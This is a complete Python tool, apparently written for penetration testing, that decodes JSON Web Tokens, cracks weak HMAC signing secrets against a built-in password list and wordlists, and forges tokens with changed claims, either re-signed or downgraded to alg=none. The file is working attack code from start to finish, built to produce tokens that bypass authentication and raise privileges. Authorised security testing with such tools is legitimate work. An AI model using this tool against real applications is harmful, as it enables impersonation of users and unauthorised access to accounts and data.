#!/usr/bin/env python3
"""jwt_forge — offline JWT analysis and forging (no network, no brute force).

Commands:
  decode  TOKEN                     header/payload + signature state
  crack   TOKEN [--wordlist FILE]   try weak HMAC secrets (builtin list first)
  forge   TOKEN --claim k=v ...     re-sign with a known secret, or alg=none
          [--secret S] [--alg none|hs256]

Why offline: testing "alg=none accepted" needs a crafted token, and doing that
against a live host without a scoped, deliberate request is how false positives
(and out-of-scope traffic) happen. Forging here, verification stays an explicit
step in the mission.
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys

WEAK = [
    "secret", "password", "123456", "12345678", "jwt", "key", "admin", "changeme",
    "your-256-bit-secret", "supersecret", "test", "qwerty", "letmein", "token",
    "s3cr3t", "secretkey", "mysecret", "jwtsecret", "dev", "development",
]


def b64d(seg):
    seg += "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg)


def b64e(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def split(token):
    parts = token.strip().split(".")
    if len(parts) != 3:
        raise SystemExit("not a JWT: expected 3 segments, got %d" % len(parts))
    return parts


def decode(token):
    h, p, s = split(token)
    head = json.loads(b64d(h))
    body = json.loads(b64d(p))
    print("header :", json.dumps(head, ensure_ascii=False))
    print("payload:", json.dumps(body, ensure_ascii=False))
    print("sig_len:", len(s), "| alg:", head.get("alg"))
    exp = body.get("exp")
    if isinstance(exp, int):
        import datetime
        print("exp    :", datetime.datetime.utcfromtimestamp(exp).isoformat() + "Z")
    return head, body, s


def sign_hs256(head, body, secret):
    h = b64e(json.dumps(head, separators=(",", ":")).encode())
    p = b64e(json.dumps(body, separators=(",", ":")).encode())
    sig = hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{b64e(sig)}"


def verify_hs256(token, secret):
    h, p, s = split(token)
    sig = hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
    return hmac.compare_digest(b64e(sig), s)


def crack(token, wordlist):
    secrets = list(WEAK)
    if wordlist:
        with open(wordlist, encoding="utf-8", errors="replace") as f:
            secrets += [ln.strip() for ln in f if ln.strip()]
    for cand in secrets:
        try:
            if verify_hs256(token, cand):
                print(f"FOUND secret: {cand!r} (checked {secrets.index(cand)+1})")
                return cand
        except Exception:
            continue
    print(f"not found in {len(secrets)} candidates")
    return None


def forge(token, claims, secret, alg):
    head, body, _ = split(token)
    h = json.loads(b64d(head))
    b = json.loads(b64d(body))
    for c in claims:
        if "=" not in c:
            raise SystemExit("claim must be k=v: %r" % c)
        k, v = c.split("=", 1)
        try:
            b[k] = json.loads(v)
        except Exception:
            b[k] = v

    if alg == "none":
        h["alg"] = "none"
        out = f"{b64e(json.dumps(h, separators=(',',':')).encode())}." \
              f"{b64e(json.dumps(b, separators=(',',':')).encode())}."
    else:
        h["alg"] = "HS256"
        if not secret:
            raise SystemExit("--secret required for hs256")
        out = sign_hs256(h, b, secret)
    print(out)
    return out


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)

    d = sub.add_parser("decode")
    d.add_argument("token")

    c = sub.add_parser("crack")
    c.add_argument("token")
    c.add_argument("--wordlist", default="")

    f = sub.add_parser("forge")
    f.add_argument("token")
    f.add_argument("--claim", action="append", default=[])
    f.add_argument("--secret", default="")
    f.add_argument("--alg", default="hs256", choices=["hs256", "none"])

    a = ap.parse_args()
    if a.cmd == "decode":
        decode(a.token)
        return 0
    if a.cmd == "crack":
        return 0 if crack(a.token, a.wordlist) else 1
    forge(a.token, a.claim, a.secret, a.alg)
    return 0


if __name__ == "__main__":
    sys.exit(main())
